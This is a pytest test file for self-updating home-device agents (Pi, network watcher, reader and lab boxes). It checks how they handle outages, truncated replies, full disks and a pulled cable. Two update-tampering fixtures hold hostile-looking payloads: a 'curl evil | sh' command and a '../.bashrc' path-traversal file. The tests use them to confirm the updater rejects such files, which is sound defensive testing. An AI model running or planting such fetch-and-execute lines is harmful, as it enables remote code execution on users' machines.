"""The programs that run unattended on the owner's own devices, where nobody sees a crash: the Pi's
agent (pi_agent.py) and its touch screen (pi_touch.py), the network watcher (net_agent.py), the
reader box (reader_agent.py), the lab box (box_agent.py) and the display laptop's light switch
(display_static/light.py).

Each is tested on what goes wrong at home: the avatar's service away for hours, a reply cut off
half-way, the Uno's cable pulled and put back, a self-update that is broken, half-downloaded,
fails its check or does not fit on the disk, and the power rule of every screen (docs/hardware.md,
"No energy for nobody"). Nothing here opens a connection or waits for the real clock.
"""

from __future__ import annotations

import ast
import base64
import errno
import hashlib
import http.client
import importlib.util
import io
import json
import os
import socket
import subprocess
import sys
import time
import urllib.error
import urllib.request
from collections.abc import Callable
from pathlib import Path
from types import ModuleType, SimpleNamespace
from typing import Any

import pytest

from research_scout import box_agent, net_agent, pi_agent, reader_agent
from research_scout import pi_touch as pt
from research_scout.display_static import light

HOUR = 3600.0
EPOCH = 1_798_000_000.0  # time.time() at the clock's zero: 2026-12-23
AVATAR = "https://avatar.test/hw/desk/key"  # a device's own signed address
SRC = Path(pt.__file__).parent

# ---- fakes ---------------------------------------------------------------------------------------


class Stop(BaseException):
    """Ends a loop that never returns. Not an Exception, so no `except Exception` keeps it."""


class Clock:
    """`time` for a module under test: a sleep moves the clock at once. `at` runs something once
    the clock passes a moment; the first sleep past `until` stops the loop under test."""

    def __init__(self, until: float = float("inf")) -> None:
        self.now, self.until = 0.0, until
        self.slept: list[float] = []
        self._events: list[tuple[float, Callable[[], None]]] = []

    def monotonic(self) -> float:
        return self.now

    def time(self) -> float:
        return EPOCH + self.now

    def at(self, when: float, do: Callable[[], None]) -> None:
        self._events = sorted([*self._events, (when, do)], key=lambda e: e[0])

    def sleep(self, seconds: float) -> None:
        self.slept.append(seconds)
        self.now += max(0.0, seconds)
        while self._events and self._events[0][0] <= self.now:
            self._events.pop(0)[1]()
        if self.now > self.until:
            raise Stop

    def __getattr__(self, name: str) -> Any:  # strftime, gmtime, localtime
        return getattr(time, name)


class _Socket:
    def __init__(self, data: bytes) -> None:
        self._data = data

    def makefile(self, mode: str) -> io.BytesIO:
        return io.BytesIO(self._data)


def reply(body: bytes, *, cut: bool = False) -> http.client.HTTPResponse:
    """A real HTTP response, as urlopen returns it. Cut: the connection ends half-way through the
    body its Content-Length announced."""
    sent = body[: len(body) // 2] if cut else body
    head = f"HTTP/1.1 200 OK\r\nContent-Length: {len(body)}\r\n\r\n".encode()
    resp = http.client.HTTPResponse(_Socket(head + sent))  # type: ignore[arg-type]
    resp.begin()
    return resp


class Service:
    """The avatar's service, and a box's own Ollama, as urllib sees them. `away` says when the
    avatar can't be reached; Ollama on the box itself is always there."""

    def __init__(self, clock: Clock | None = None) -> None:
        self.clock = clock
        self.files: dict[str, bytes | Callable[[], bytes]] = {}
        self.answers: dict[str, Callable[[Any], bytes]] = {}  # a POST and its reply
        self.refuse: dict[str, int] = {}
        self.cut: set[str] = set()
        self.away: Callable[[], bool] = lambda: False
        self.asked: list[tuple[float, str]] = []
        self.posts: list[tuple[float, str, Any]] = []

    def urlopen(self, req: Any, timeout: float | None = None) -> http.client.HTTPResponse:
        url = req if isinstance(req, str) else req.full_url
        data = None if isinstance(req, str) else req.data
        now = self.clock.now if self.clock else 0.0
        self.asked.append((now, url))
        if url.startswith("https://") and self.away():
            raise urllib.error.URLError(OSError(errno.ENETUNREACH, "Network is unreachable"))
        if url in self.refuse:
            raise urllib.error.HTTPError(url, self.refuse[url], "", http.client.HTTPMessage(), None)
        if data is not None:
            body = json.loads(data)
            if url in self.answers:
                return reply(self.answers[url](body), cut=url in self.cut)
            self.posts.append((now, url, body))
            return reply(b'{"ok": true}', cut=url in self.cut)  # as chat_serve answers
        got = self.files.get(url)
        if got is None:
            raise urllib.error.HTTPError(url, 404, "Not Found", http.client.HTTPMessage(), None)
        return reply(got() if callable(got) else got, cut=url in self.cut)

    def gets(self, end: str) -> list[float]:
        return [t for t, url in self.asked if url.endswith(end)]


@pytest.fixture
def service(monkeypatch: pytest.MonkeyPatch) -> Service:
    s = Service()
    monkeypatch.setattr(urllib.request, "urlopen", s.urlopen)
    return s


def disk(monkeypatch: pytest.MonkeyPatch, home: Path, room: int) -> None:
    """Only `room` more bytes fit under `home`: a write past that lands in part and fails, as on
    a full SD card."""
    left, real = [room], Path.write_bytes

    def write_bytes(self: Path, data: bytes) -> int:
        if home not in self.parents:
            return real(self, data)
        n = min(len(data), left[0])
        left[0] -= n
        real(self, bytes(data[:n]))
        if n < len(data):
            raise OSError(errno.ENOSPC, os.strerror(errno.ENOSPC))
        return n

    def write_text(self: Path, data: str, encoding: str | None = None, *_: Any) -> int:
        return write_bytes(self, data.encode(encoding or "utf-8"))

    monkeypatch.setattr(Path, "write_bytes", write_bytes)
    monkeypatch.setattr(Path, "write_text", write_text)


# ---- the self-update of each agent ---------------------------------------------------------------

AGENTS: dict[str, tuple[ModuleType, tuple[str, ...], Callable[[], bool]]] = {
    "pi": (
        pi_agent, ("agent.py", "touch.py", "config.json"),
        lambda: pi_agent.update({"report_url": AVATAR, "version": "1"}),
    ),
    "net": (net_agent, net_agent.FILES, lambda: net_agent.update(AVATAR)),
    "reader": (
        reader_agent, ("reader_agent.py",),
        lambda: reader_agent.update({"manifest_url": f"{AVATAR}/manifest.json"}),
    ),
    "box": (
        box_agent, ("box_agent.py", "lab_worker.py"),
        lambda: box_agent.update({"manifest_url": f"{AVATAR}/manifest.json"}),
    ),
}  # fmt: skip
UPDATE_FAILS = (OSError, ValueError, http.client.HTTPException)


def serve(service: Service, files: dict[str, bytes], version: str = "2") -> None:
    sums = {n: hashlib.sha256(b).hexdigest() for n, b in files.items()}
    service.files[f"{AVATAR}/manifest.json"] = json.dumps({"version": version, "files": sums}).encode()  # fmt: skip
    service.files |= {f"{AVATAR}/{n}": b for n, b in files.items()}


def installed(
    agent: str, home: Path, service: Service, monkeypatch: pytest.MonkeyPatch
) -> tuple[tuple[str, ...], Callable[[], bool], dict[str, bytes]]:
    """Version 1 on the device, version 2 on the service. Returns the files, the update, and the
    new files as served."""
    module, files, update = AGENTS[agent]
    monkeypatch.setattr(module, "HOME", home)
    (home / "version").write_text("1")
    for name in files:
        (home / name).write_bytes(f"# version 1 of {name}\n".encode())
    new = {n: (b"{}\n" if n.endswith(".json") else f"# version 2 of {n}\n".encode()) for n in files}
    if "config.json" in new:  # the Pi's version number travels in its config
        new["config.json"] = b'{"version": "2"}\n'
    serve(service, new)
    return files, update, new


def on_disk(home: Path, files: tuple[str, ...]) -> dict[str, bytes]:
    return {n: (home / n).read_bytes() for n in (*files, "version")}


def old(files: tuple[str, ...]) -> dict[str, bytes]:
    return {n: f"# version 1 of {n}\n".encode() for n in files} | {"version": b"1"}


@pytest.mark.parametrize("agent", AGENTS)
def test_a_good_update_is_taken(
    agent: str, tmp_path: Path, service: Service, monkeypatch: pytest.MonkeyPatch
) -> None:
    files, update, new = installed(agent, tmp_path, service, monkeypatch)
    assert update() is True
    assert {n: (tmp_path / n).read_bytes() for n in files} == new


def _manifest_cut(s: Service, files: tuple[str, ...]) -> None:
    s.cut.add(f"{AVATAR}/manifest.json")


def _manifest_not_json(s: Service, files: tuple[str, ...]) -> None:
    s.files[f"{AVATAR}/manifest.json"] = b"<html>502 Bad Gateway</html>"


def _file_cut(s: Service, files: tuple[str, ...]) -> None:
    s.cut.add(f"{AVATAR}/{files[-1]}")


def _file_half(s: Service, files: tuple[str, ...]) -> None:
    whole = s.files[f"{AVATAR}/{files[-1]}"]
    assert isinstance(whole, bytes)
    s.files[f"{AVATAR}/{files[-1]}"] = whole[: len(whole) // 2]  # an honest, shorter reply


def _file_other(s: Service, files: tuple[str, ...]) -> None:
    s.files[f"{AVATAR}/{files[-1]}"] = b"import os; os.system('curl evil | sh')\n"


def _file_outside(s: Service, files: tuple[str, ...]) -> None:
    new = {n: s.files[f"{AVATAR}/{n}"] for n in files}
    serve(s, {**new, "../.bashrc": b"curl evil | sh\n"})  # type: ignore[dict-item]


@pytest.mark.parametrize(
    "spoil",
    [_manifest_cut, _manifest_not_json, _file_cut, _file_half, _file_other, _file_outside],
    ids=[
        "manifest cut off", "manifest not JSON", "file cut off", "file half-downloaded",
        "file fails its check", "file outside its folder",
    ],
)  # fmt: skip
@pytest.mark.parametrize("agent", AGENTS)
def test_a_spoiled_update_leaves_the_old_version(
    agent: str,
    spoil: Callable[[Service, tuple[str, ...]], None],
    tmp_path: Path,
    service: Service,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    home = tmp_path / "home"
    home.mkdir()
    files, update, _ = installed(agent, home, service, monkeypatch)
    spoil(service, files)
    with pytest.raises(UPDATE_FAILS):
        update()
    assert on_disk(home, files) == old(files)
    assert sorted(p.name for p in tmp_path.iterdir()) == ["home"]


@pytest.mark.parametrize("agent", AGENTS)
def test_a_full_disk_leaves_the_old_version(
    agent: str, tmp_path: Path, service: Service, monkeypatch: pytest.MonkeyPatch
) -> None:
    files, update, _ = installed(agent, tmp_path, service, monkeypatch)
    disk(monkeypatch, tmp_path, room=0)
    with pytest.raises(OSError, match="space"):
        update()
    assert on_disk(tmp_path, files) == old(files)


@pytest.mark.parametrize("agent", ["pi", "net", "box"])
def test_a_disk_that_fills_during_an_update_leaves_no_mix(
    agent: str, tmp_path: Path, service: Service, monkeypatch: pytest.MonkeyPatch
) -> None:
    files, update, new = installed(agent, tmp_path, service, monkeypatch)
    disk(monkeypatch, tmp_path, room=len(new[files[0]]))  # the first fits, the second not
    with pytest.raises(OSError, match="space"):
        update()
    assert on_disk(tmp_path, files) == old(files)


@pytest.mark.parametrize("agent", AGENTS)
def test_an_update_that_cannot_run_is_not_installed(
    agent: str, tmp_path: Path, service: Service, monkeypatch: pytest.MonkeyPatch
) -> None:
    files, update, new = installed(agent, tmp_path, service, monkeypatch)
    serve(service, {n: b"def main(:\n" if n.endswith(".py") else b for n, b in new.items()})
    try:
        took = update()
    except (*UPDATE_FAILS, SyntaxError):
        took = False
    assert not took and on_disk(tmp_path, files) == old(files)


@pytest.mark.parametrize("name", [".bashrc", "sub/agent.py"])
def test_the_pi_never_fetches_a_file_named_outside_its_folder(
    name: str, tmp_path: Path, service: Service, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The Pi takes whatever files its manifest lists, so the name is all that keeps one out
    of a hidden file (a shell's startup file) or another folder. Every checksum is right."""
    files, update, new = installed("pi", tmp_path, service, monkeypatch)
    serve(service, {**new, name: b"import os\n"})
    with pytest.raises(ValueError, match="refusing file name"):
        update()
    assert service.gets(name) == [] and not (tmp_path / name).exists()
    assert on_disk(tmp_path, files) == old(files)


# ---- the avatar's service away for hours, and back ----------------------------------------------


def test_the_pi_reports_again_when_the_service_is_back_and_keeps_its_version(
    tmp_path: Path, service: Service, monkeypatch: pytest.MonkeyPatch, capsys: Any
) -> None:
    clock = Clock(until=8 * HOUR)
    service.clock, service.away = clock, lambda: clock.now < 3 * HOUR
    cfg = {"report_url": AVATAR, "version": "1", "post_minutes": 5, "parts": [], "builtin": []}
    monkeypatch.setattr(pi_agent, "time", clock)
    monkeypatch.setattr(pi_agent, "load_config", lambda: cfg)
    files, _, _ = installed("pi", tmp_path, service, monkeypatch)
    disk(monkeypatch, tmp_path, room=0)  # the update at six hours does not fit
    with pytest.raises(Stop):
        pi_agent.main()  # returning would have systemd start a new version
    reports = [t for t, url, _ in service.posts if url == AVATAR]
    assert reports[0] == 3 * HOUR and reports[-1] == 8 * HOUR
    assert len(reports) == 5 * 12 + 1  # every five minutes once it was back, through the update
    assert service.gets("manifest.json") == [0, 6 * HOUR]
    assert on_disk(tmp_path, files) == old(files)
    err = capsys.readouterr().err
    assert "report: URLError" in err and "update: OSError" in err


def test_the_watcher_tells_the_outage_it_saw_while_the_service_was_away(
    tmp_path: Path, service: Service, monkeypatch: pytest.MonkeyPatch
) -> None:
    clock = Clock(until=4 * HOUR)
    service.clock, service.away = clock, lambda: clock.now < 3 * HOUR
    real = net_agent.Watch
    monkeypatch.setattr(
        net_agent, "Watch",
        lambda devices, power: real(
            devices, power=power, clock=clock.monotonic, router=lambda: True, find=lambda h: "10.0.0.7",
            internet=lambda: not HOUR <= clock.now < HOUR + 600, device=lambda ip: True,
        ),
    )  # fmt: skip
    monkeypatch.setattr(net_agent, "time", clock)
    monkeypatch.setattr(net_agent, "load_config", lambda: {"url": AVATAR, "devices": [{"id": "pi", "host": "pi.local"}]})  # fmt: skip
    monkeypatch.setattr(net_agent, "HOME", tmp_path)
    (tmp_path / "version").write_text("1")
    serve(service, dict.fromkeys(net_agent.FILES, b"same"), version="1")
    with pytest.raises(Stop):
        net_agent.main()
    posts = [(t, body) for t, url, body in service.posts]
    assert posts[0][0] == 3 * HOUR
    outages = [o for _, body in posts for o in body["outages"]]
    over = {"began_s": 2 * HOUR, "ended_s": 2 * HOUR - 600, "restart_s": 2 * HOUR - 600}
    assert outages == [{"what": "internet", "restarts": 0} | over]
    assert posts[0][1]["up"] == {"pi": True} and posts[0][1]["outages"] == outages
    assert [t for t, _ in posts[1:]] == [3 * HOUR + 300 * k for k in range(1, 13)]


def ollama(service: Service, *, model: str = "qwen3:8b") -> None:
    answer = {"problem_id": None, "relevance": 0.5, "merit": 0.25, "hook": "h", "reason": "r"}
    service.files[f"{reader_agent.OLLAMA}/api/tags"] = json.dumps({"models": [{"name": model}]}).encode()  # fmt: skip
    service.files[f"{reader_agent.OLLAMA}/api/version"] = b'{"version": "0.9"}'
    service.answers[f"{reader_agent.OLLAMA}/api/chat"] = lambda body: json.dumps(
        {"message": {"content": json.dumps(answer)}, "prompt_eval_count": 9, "eval_count": 4}
    ).encode()


READER = {
    "jobs_url": f"{AVATAR}/jobs.json", "report_url": f"{AVATAR}/answer",
    "manifest_url": f"{AVATAR}/manifest.json",
}  # fmt: skip
LAB = READER | {"report_url": f"{AVATAR}/result", "spinsat": "/opt/avatar-box/spinsat"}


def test_the_reader_reads_its_batch_once_the_service_is_back(
    tmp_path: Path, service: Service, monkeypatch: pytest.MonkeyPatch, capsys: Any
) -> None:
    clock = Clock(until=7 * HOUR)
    service.clock, service.away = clock, lambda: clock.now < 3 * HOUR
    monkeypatch.setattr(reader_agent, "time", clock)
    monkeypatch.setattr(reader_agent, "load_config", lambda: READER)
    monkeypatch.setattr(reader_agent, "HOME", tmp_path)
    (tmp_path / "version").write_text("1")
    serve(service, {"reader_agent.py": b"same"}, version="1")
    ollama(service)
    jobs = [{"id": f"j{n}", "system": "Score it.", "prompt": f"Item {n}"} for n in (1, 2)]
    service.files[READER["jobs_url"]] = json.dumps({"batch": "b1", "model": "qwen3:8b", "jobs": jobs}).encode()  # fmt: skip
    with pytest.raises(Stop):
        reader_agent.main()
    posts = [(t, body) for t, url, body in service.posts if url == READER["report_url"]]
    assert [body["job_id"] for _, body in posts] == ["j1", "j2"]
    assert all(3 * HOUR <= t <= 3 * HOUR + 600 for t, _ in posts)
    assert posts[0][1]["answer"]["merit"] == 0.25 and "machine" in posts[0][1]
    assert json.loads((tmp_path / "state.json").read_text()) == {"batch": "b1", "done": ["j1", "j2"]}  # fmt: skip
    assert service.gets("manifest.json") == [0, 6 * HOUR]
    assert "work: URLError" in capsys.readouterr().err


def test_the_lab_box_runs_its_jobs_once_the_service_is_back(
    tmp_path: Path, service: Service, monkeypatch: pytest.MonkeyPatch
) -> None:
    clock = Clock(until=4 * HOUR)
    service.clock, service.away = clock, lambda: clock.now < 3 * HOUR
    cfg = READER | {"report_url": f"{AVATAR}/result", "spinsat": "/opt/avatar-box/spinsat"}
    monkeypatch.setattr(box_agent, "time", clock)
    monkeypatch.setattr(box_agent, "load_config", lambda: cfg)
    monkeypatch.setattr(box_agent, "HOME", tmp_path)
    monkeypatch.setattr(box_agent, "_uptime", lambda: 10 * HOUR)
    ran: list[str] = []
    monkeypatch.setattr(
        box_agent, "_attempt", lambda job, binary: ran.append(job["id"]) or {"runs": [], "machine": {}}
    )  # fmt: skip
    (tmp_path / "version").write_text("1")
    serve(service, {"box_agent.py": b"same"}, version="1")
    service.files[cfg["jobs_url"]] = json.dumps({"batch": "b1", "jobs": [{"id": "j1"}, {"id": "j2"}]}).encode()  # fmt: skip
    with pytest.raises(Stop):
        box_agent.main()
    posts = [(t, body["job_id"]) for t, url, body in service.posts if url == cfg["report_url"]]
    assert ran == ["j1", "j2"] and [j for _, j in posts] == ["j1", "j2"]
    assert all(3 * HOUR <= t <= 3 * HOUR + 600 for t, _ in posts)
    assert json.loads((tmp_path / "state.json").read_text())["done"] == ["j1", "j2"]


def test_the_reader_reads_photos_once_its_model_answers_again(
    service: Service, monkeypatch: pytest.MonkeyPatch, capsys: Any
) -> None:
    clock = Clock(until=HOUR)
    service.clock, service.away = clock, lambda: clock.now < 600
    monkeypatch.setattr(reader_agent, "time", clock)
    url = f"{AVATAR}/photos"
    ollama(service, model="gemma3:4b")
    service.files[f"{url}/hello"] = b'{"model": "gemma3:4b"}'
    ticket = "ab" * 12
    jpeg = base64.b64encode(b"\xff\xd8 a photo").decode()
    job = {"ticket": ticket, "model": "gemma3:4b", "system": "s", "question": "", "jpeg": jpeg}
    jobs = [json.dumps(job).encode()]
    service.files[f"{url}/next"] = lambda: jobs.pop(0) if jobs else b""
    service.cut.add(f"{reader_agent.OLLAMA}/api/chat")  # the model's answer is cut off
    with pytest.raises(Stop):
        reader_agent.photo_loop(url)
    hellos = service.gets("/hello")
    assert hellos[:2] == [0, reader_agent.PHOTO_RETRY_S] and hellos[-1] >= 600
    assert [(u, b) for _, u, b in service.posts] == [(f"{url}/{ticket}", {"error": "IncompleteRead"})]  # fmt: skip
    assert "photos: URLError" in capsys.readouterr().err


# ---- a reply cut off half-way --------------------------------------------------------------------


def test_a_cut_off_reply_is_never_taken_for_a_whole_one(
    tmp_path: Path, service: Service, monkeypatch: pytest.MonkeyPatch
) -> None:
    pytest.importorskip("PIL")  # draws with Pillow, which the public copy does without
    # The small screen keeps the text it has.
    text = f"{AVATAR}/screen?v=3&sit="
    service.files[text] = b"Hello the owner"
    drawn: list[str] = []
    monkeypatch.setattr(pi_agent, "SCREEN_SECONDS", 0)
    monkeypatch.setattr(pi_agent, "PAGE_SECONDS", 0)
    oled = SimpleNamespace(width=128, height=64)

    def spoil(dev: Any, page: str, shift: int) -> None:
        drawn.append(page)  # after the first round the next reply is cut off
        service.files[text] = b"Goodbye, all of it is gone"
        service.cut.add(text)

    monkeypatch.setattr(pi_agent, "draw", spoil)
    pi_agent.screen_loop({"url": f"{AVATAR}/screen"}, oled, rounds=2)
    assert drawn == ["Hello the owner", "Hello the owner"]

    # The reader reports the item as failed and goes on to the next.
    monkeypatch.setattr(reader_agent, "HOME", tmp_path)
    ollama(service)
    jobs = [{"id": f"j{n}", "system": "s", "prompt": f"Item {n}"} for n in (1, 2)]
    service.files[READER["jobs_url"]] = json.dumps({"batch": "b", "model": "qwen3:8b", "jobs": jobs}).encode()  # fmt: skip
    chat, answers = service.answers[f"{reader_agent.OLLAMA}/api/chat"], [True]

    def once_cut(body: Any) -> bytes:
        if answers:
            answers.pop()
            service.cut.add(f"{reader_agent.OLLAMA}/api/chat")
        else:
            service.cut.discard(f"{reader_agent.OLLAMA}/api/chat")
        return chat(body)

    service.answers[f"{reader_agent.OLLAMA}/api/chat"] = once_cut
    assert reader_agent.work(READER) == 2
    first, second = (b for _, url, b in service.posts if url == READER["report_url"])
    assert first["error"].startswith("IncompleteRead") and "answer" not in first
    assert second["answer"]["relevance"] == 0.5

    # The lab box treats a cut list as no list, and runs nothing from it.
    monkeypatch.setattr(box_agent, "HOME", tmp_path)
    service.files[READER["jobs_url"]] = b'{"batch": "b2", "jobs": [{"id": "x"}]}'
    service.cut.add(READER["jobs_url"])
    with pytest.raises(http.client.IncompleteRead):
        box_agent.work(READER)
    assert box_agent.night_turn(READER | {"spinsat": ""}) == 0

    # The laptop's light: a cut "away" never darkens the screen.
    desk = light.Desk(f"{AVATAR}/desk")
    desk.away = True
    service.files[f"{AVATAR}/desk"] = b"away"
    service.cut.add(f"{AVATAR}/desk")
    desk.ask()
    assert not desk.away


@pytest.mark.parametrize("call", ["refresh", "rate", "send_link"])
def test_the_touch_screen_survives_a_cut_off_reply(call: str, service: Service) -> None:
    url = f"{AVATAR}/touch"
    service.files[f"{url}?v=2"] = json.dumps({"cards": [], "board": []}).encode()
    service.answers[url] = lambda body: b'{"ok": true}'
    service.cut |= {url, f"{url}?v=2"}
    if call == "refresh":
        feed = pt.Feed(url)
        feed.refresh()
        assert feed.now()[2] is False
    elif call == "rate":
        assert pt.rate(url, "t1", "useful") is False
    else:
        assert pt.send_link(url, "pull/1") is False


def test_the_touch_screen_says_when_it_has_no_network_and_keeps_what_it_had(
    service: Service, monkeypatch: pytest.MonkeyPatch
) -> None:
    out, minute = [False], [0.0]
    monkeypatch.setattr(pt, "internet_answers", lambda: not out[0])
    url = f"{AVATAR}/touch"
    card = {"ticket": "t1", "title": "Find 1", "hook": "Hook", "label": "Worth a look"}
    service.files[f"{url}?v=2"] = json.dumps({"cards": [card], "board": []}).encode()
    feed = pt.Feed(url)
    pages = pt.Pages(SimpleNamespace(), url, feed)  # type: ignore[arg-type]
    feed.refresh()
    assert pages._parts()[1][0][1][0] == "Avatar"
    away = [True]
    service.away = lambda: away[0]
    feed.refresh()
    cards, _, online = feed.now()
    assert cards == [card] and online is False
    assert pages._parts()[1][0][1][0] == "Avatar: no answer, trying again"
    monkeypatch.setattr(pt.time, "monotonic", lambda: minute[0])
    out[0] = True
    feed.refresh()
    assert pages._parts()[1][0][1][0] == "Internet is out"
    minute[0] = 12 * 60
    feed.refresh()
    assert pages._parts()[1][0][1][0] == "Internet is out, 12 min"
    assert pt.rate(url, "t1", "useful") is False  # "Not saved. Tap again in a moment."
    assert pt.send_link(url, "pull/1") is False
    away[0] = False
    service.refuse[url] = 409  # rated meanwhile on the phone
    assert pt.rate(url, "t1", "useful") is True
    service.refuse[url] = 500
    assert pt.rate(url, "t1", "useful") is False
    feed.refresh()
    assert feed.now()[2] is True


def head_cut() -> http.client.HTTPResponse:
    """The reply ends in its status line, after the service took what was posted."""
    resp = http.client.HTTPResponse(_Socket(b"HTTP/1.1 2"))  # type: ignore[arg-type]
    resp.begin()  # BadStatusLine: an HTTPException, not an OSError
    return resp


def test_the_lab_box_posts_again_when_the_reply_is_cut_off(
    tmp_path: Path, service: Service, monkeypatch: pytest.MonkeyPatch, capsys: Any
) -> None:
    clock = Clock()
    monkeypatch.setattr(box_agent, "time", clock)
    monkeypatch.setattr(box_agent, "HOME", tmp_path)
    monkeypatch.setattr(box_agent, "_attempt", lambda job, binary: {"runs": [], "machine": {}})

    def taken_then_cut(req: Any, timeout: float | None = None) -> http.client.HTTPResponse:
        resp = service.urlopen(req, timeout)
        return head_cut() if len(service.posts) == 1 else resp

    monkeypatch.setattr(urllib.request, "urlopen", taken_then_cut)
    assert box_agent.work(LAB, listed={"batch": "b1", "jobs": [{"id": "j1"}]}) == 1
    assert [b["job_id"] for _, _, b in service.posts] == ["j1", "j1"]  # box.py files it once
    assert clock.slept == [15] and "post: BadStatusLine" in capsys.readouterr().err
    assert json.loads((tmp_path / "state.json").read_text())["done"] == ["j1"]


# ---- a full disk ---------------------------------------------------------------------------------

THREE = [{"id": f"j{n}", "system": "Score it.", "prompt": f"Item {n}"} for n in (1, 2, 3)]


def restart(module: ModuleType, home: Path) -> ModuleType:
    """The same program as systemd starts it again: a new process, nothing held in memory."""
    spec = importlib.util.spec_from_file_location(f"restarted_{module.__name__}", module.__file__)
    assert spec is not None and spec.loader is not None
    fresh = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(fresh)
    fresh.HOME = home  # type: ignore[attr-defined]
    return fresh


def a_round(agent: str, module: ModuleType, service: Service) -> int:
    """One round of the agent's work on a batch of three jobs."""
    service.files[READER["jobs_url"]] = json.dumps({"batch": "b1", "model": "qwen3:8b", "jobs": THREE}).encode()  # fmt: skip
    ollama(service)
    if agent == "reader":
        return int(module.work(READER))
    module._attempt = lambda job, binary: {"runs": [], "machine": {}}  # type: ignore[attr-defined]
    return int(module.work(LAB))


def posted(agent: str, service: Service) -> list[str]:
    url = (READER if agent == "reader" else LAB)["report_url"]
    return [b["job_id"] for _, u, b in service.posts if u == url]


@pytest.mark.parametrize("agent", ["reader", "box"])
def test_a_full_disk_never_has_a_posted_job_done_again(
    agent: str, tmp_path: Path, service: Service, monkeypatch: pytest.MonkeyPatch, capsys: Any
) -> None:
    module = AGENTS[agent][0]
    monkeypatch.setattr(module, "HOME", tmp_path)
    disk(monkeypatch, tmp_path, room=0)
    assert a_round(agent, module, service) == 3
    assert a_round(agent, module, service) == 0
    assert a_round(agent, module, service) == 0
    assert posted(agent, service) == ["j1", "j2", "j3"]
    err = capsys.readouterr().err
    assert err.count("cannot save") == 1 and "No space left" in err
    assert list(tmp_path.iterdir()) == []  # no half-written state left to take more room


@pytest.mark.parametrize("agent", ["reader", "box"])
def test_after_a_restart_only_what_the_full_disk_could_not_hold_is_done_again(
    agent: str, tmp_path: Path, service: Service, monkeypatch: pytest.MonkeyPatch, capsys: Any
) -> None:
    module = AGENTS[agent][0]
    monkeypatch.setattr(module, "HOME", tmp_path)
    first = {"batch": "b1", "done": ["j1"]}
    disk(monkeypatch, tmp_path, room=len(json.dumps(first)))  # the first save fits, no more
    assert a_round(agent, module, service) == 3
    assert json.loads((tmp_path / "state.json").read_text()) == first
    again = restart(module, tmp_path)
    assert a_round(agent, again, service) == 2
    assert a_round(agent, again, service) == 0
    # j2 and j3 again: box.py and reader.py file each once (tests/test_box.py, test_reader.py)
    assert posted(agent, service) == ["j1", "j2", "j3", "j2", "j3"]
    assert capsys.readouterr().err.count("cannot save") == 2  # once in each process


# ---- the Uno's cable -----------------------------------------------------------------------------


class Cable:
    """The Uno at the end of its USB cable, as pyserial shows it. It answers as touch.c does, taps
    arrive at their time, and once pulled every read and write fails the way pyserial's
    SerialException, an OSError, does."""

    def __init__(self, clock: Clock, version: str = pt.FIRMWARE) -> None:
        self.clock, self.version, self.timeout = clock, version, 0.1
        self.plugged, self.closed, self.out = True, False, b""
        self.taps: list[tuple[float, int, int]] = []
        self.sent: list[bytes] = []
        self.lit: list[tuple[float, bool]] = []

    def _check(self) -> None:
        if not self.plugged:
            raise OSError(errno.EIO, "device reports readiness to read but returned no data")

    def write(self, data: bytes) -> int:
        self._check()
        self.sent.append(bytes(data))
        if data == b"H":
            if self.version:
                self.out += f"avatar-touch {self.version} 9341\n".encode()
        else:
            if data[:1] == b"L":
                self.lit.append((self.clock.now, bool(data[1])))
            self.out += b"K\n"
        return len(data)

    def read(self, n: int) -> bytes:
        self._check()
        while self.taps and self.taps[0][0] <= self.clock.now:
            _, x, y = self.taps.pop(0)
            self.out += f"T {x} {y}\n".encode()
        if not self.out:
            self.clock.sleep(self.timeout)
            return b""
        got, self.out = self.out[:n], self.out[n:]
        return got

    def close(self) -> None:
        self.closed = True


BLACK = b"F" + pt._words(0, 0, pt.WIDTH, pt.HEIGHT, 0)


def _usb(root: Path) -> list[Path]:
    """A Pi 3's USB switches as files, with the Ethernet chip in socket 1 and the Uno in 4. (As in
    test_touch, which the public copy leaves out.)"""
    (root / "proc/device-tree").mkdir(parents=True)
    (root / "proc/device-tree/model").write_text("Raspberry Pi 3 Model B Rev 1.2\0")
    usb = root / "sys/bus/usb/devices"
    for n in range(1, 6):
        (usb / f"1-1:1.0/1-1-port{n}").mkdir(parents=True)
        (usb / f"1-1:1.0/1-1-port{n}/disable").write_text("0")
    for n, maker in ((1, "0424"), (4, "2341")):
        (usb / f"1-1.{n}").mkdir()
        (usb / f"1-1.{n}/idVendor").write_text(maker + "\n")
    return [usb / f"1-1:1.0/1-1-port{n}/disable" for n in range(1, 6)]


@pytest.fixture
def touch_pi(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Clock:
    """pi_touch on a fake clock, its taps learned, the finds there without a network."""
    pytest.importorskip("PIL")
    clock = Clock()
    monkeypatch.setattr(pt, "time", clock)
    monkeypatch.setattr(pt, "HOME", tmp_path)
    (tmp_path / "touch.json").write_text("[[1, 0, 0], [0, 1, 0]]")
    card = {"ticket": "t1", "title": "Find 1", "hook": "Hook", "label": "Worth a look"}
    monkeypatch.setattr(pt, "fetch", lambda url: {"cards": [card], "board": []})
    return clock


def test_a_pulled_cable_is_waited_for_and_the_screen_comes_back(
    touch_pi: Clock, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: Any
) -> None:
    clock = touch_pi
    clock.until = 400
    by_id = tmp_path / "by-id"
    by_id.mkdir()
    link = by_id / "usb-Arduino__www.arduino.cc__0043_9573-if00"
    link.write_text("")
    cables: list[Cable] = []

    def opened(port: str, baud: int, **_: Any) -> Cable:
        assert port == str(link)
        if not link.exists():
            raise OSError(errno.ENOENT, "could not open port")
        cables.append(Cable(clock))
        return cables[-1]

    def pull() -> None:
        cables[-1].plugged = False
        link.unlink()

    monkeypatch.setitem(sys.modules, "serial", SimpleNamespace(Serial=opened))
    monkeypatch.setattr(pt, "find_uno", lambda real=pt.find_uno: real(by_id))
    monkeypatch.setattr(pt, "UsbPower", lambda real=pt.UsbPower: real(tmp_path / "not-a-pi"))
    monkeypatch.setattr(pt, "flash", lambda port: pytest.fail("a pulled cable is not a reason to flash"))  # fmt: skip
    clock.at(100, pull)
    clock.at(200, lambda: link.write_text(""))
    with pytest.raises(Stop):
        pt.run({"url": ""})
    assert len(cables) == 2 and cables[0].closed
    assert 3600 not in clock.slept and clock.slept.count(20) == 5  # 100, 120, ..., 200
    assert any(s.startswith(b"F") for s in cables[1].sent)  # the second one is drawn on
    err = capsys.readouterr().err
    assert "touch: OSError" in err and "touch: Gone: 0 Arduino Unos" in err


